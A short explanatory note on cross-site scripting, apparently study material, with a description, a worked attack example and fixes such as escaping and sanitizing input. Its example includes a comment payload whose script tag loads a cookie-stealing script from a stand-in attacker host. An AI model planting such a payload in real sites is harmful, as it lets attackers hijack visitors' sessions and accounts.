### XSS(Cross Site Scripting)

**Description**

It's about injecting malicious scripts in web pages, so an attacker can cause a web site to render with unintended script content.

**How it works**

an attacker must first find a way to inject a payload into a web page that the victim visits.

**Example**
1. Hacker observes that your website contains an XSS vulnerability — the comments section will display whatever is typed for a new comment, even if the comment text contains HTML tags, so all script tags are executed
2. Hacker posts a new comment:
> I love the puppies in this story! They’re so cute!<script src="http://hackityhack.com/authstealer.js">
3. The `authstealer.js` script accesses the current user’s authorization cookie and sends it to a secret server for storage
4. Now, when anyone visits the webpage with Hacker’s comment, the authstealer.js script will run and steal the current user’s authorization cookie data
5. Hacker can now impersonate visitors with valid accounts on your website — e.g., Hacker could login as a user and steal the credit card information stored in the account profile of the impersonated user

**solution**
- escape untrusted input strings
- sanitize HTML input
- don’t store private information in session cookies — session data is public, for the most part
